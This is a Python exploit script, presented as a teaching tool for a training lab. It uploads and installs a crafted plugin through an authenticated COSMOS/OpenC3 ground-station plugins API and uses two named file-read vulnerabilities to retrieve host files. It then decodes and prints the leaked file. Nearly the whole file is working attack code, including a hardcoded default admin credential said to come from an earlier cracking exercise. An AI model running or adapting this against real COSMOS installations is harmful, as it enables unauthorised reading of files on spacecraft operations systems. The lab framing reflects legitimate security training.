#!/usr/bin/env python3
"""Install a COSMOS plugin through the authenticated plugins API and, for the
file-read plugins, exfiltrate the host file it leaks.

This is the ground-station attack for CVE-2026-147525 (TEMPLATE_FILE) and
CVE-2026-147526 (SECRET FILE): both reads are reachable only with the admin
role, so you run this with the credential recovered in the crack lab.

    python3 install_plugin.py ../../cosmos/target/pwnsat-template-leak/*.gem \
        --password Operator!2026 --exfil PWNLEAK LEAK

Standard library only. Teaching tool for the AE-10 lab, against your own
COSMOS 7.3.0. Do not point it at systems you do not own.
"""
from __future__ import annotations
import argparse, base64, json, os, sys, time, urllib.error, urllib.request
from urllib.parse import urlencode
from uuid import uuid4


def _send(url: str, method: str, headers: dict, data: bytes | None):
    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def _multipart(field: str, filename: str, content: bytes):
    b = uuid4().hex
    body = (
        f"--{b}\r\n"
        f'Content-Disposition: form-data; name="{field}"; filename="{filename}"\r\n'
        f"Content-Type: application/octet-stream\r\n\r\n"
    ).encode() + content + f"\r\n--{b}--\r\n".encode()
    return b, body


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("gem", help="path to the plugin .gem")
    ap.add_argument("--url", default="http://localhost:2900")
    ap.add_argument("--password", default="Operator!2026",
                    help="admin API token (the service password you recovered)")
    ap.add_argument("--scope", default="DEFAULT")
    ap.add_argument("--exfil", nargs=2, metavar=("TARGET", "COMMAND"),
                    help="after install, get_cmd TARGET COMMAND and print the leaked template")
    a = ap.parse_args()

    auth = {"Authorization": a.password}
    gem_name = os.path.basename(a.gem)
    content = open(a.gem, "rb").read()

    # Phase 1: upload the gem (the API reads it from the 'plugin' multipart field).
    boundary, body = _multipart("plugin", gem_name, content)
    h = {**auth, "Content-Type": f"multipart/form-data; boundary={boundary}"}
    st, resp = _send(f"{a.url}/openc3-api/plugins?scope={a.scope}", "POST", h, body)
    if st != 200:
        print(f"[-] phase1 failed ({st}): {resp[:200]!r}"); return 1
    plugin_hash = resp.decode()
    print(f"[+] phase1 staged {gem_name}")

    # Phase 2: install/deploy. This parses the config, triggering the read.
    h = {**auth, "Content-Type": "application/x-www-form-urlencoded"}
    data = urlencode({"plugin_hash": plugin_hash, "scope": a.scope}).encode()
    st, resp = _send(f"{a.url}/openc3-api/plugins/install/{gem_name}?scope={a.scope}", "POST", h, data)
    if st != 200:
        print(f"[-] phase2 failed ({st}): {resp[:200]!r}"); return 1
    print(f"[+] phase2 install spawned: {resp.decode().strip()}")

    if a.exfil:
        tgt, cmd = a.exfil
        print(f"[*] waiting for deploy, then exfiltrating {tgt} {cmd} ...")
        time.sleep(8)
        payload = json.dumps({"jsonrpc": "2.0", "method": "get_cmd",
                              "params": [tgt, cmd], "id": 1,
                              "keyword_params": {"scope": a.scope}}).encode()
        h = {**auth, "Content-Type": "application/json"}
        st, resp = _send(f"{a.url}/openc3-api/api?scope={a.scope}", "POST", h, payload)
        try:
            tmpl = json.loads(resp)["result"]["template"]
        except Exception:
            print(f"[-] no template in response ({st}): {resp[:200]!r}"); return 1
        raw = base64.b64decode(tmpl)
        print(f"[+] exfiltrated {len(raw)} bytes of a host file via get_cmd:")
        print("    " + raw.decode(errors="replace").splitlines()[0])
    return 0


if __name__ == "__main__":
    sys.exit(main())
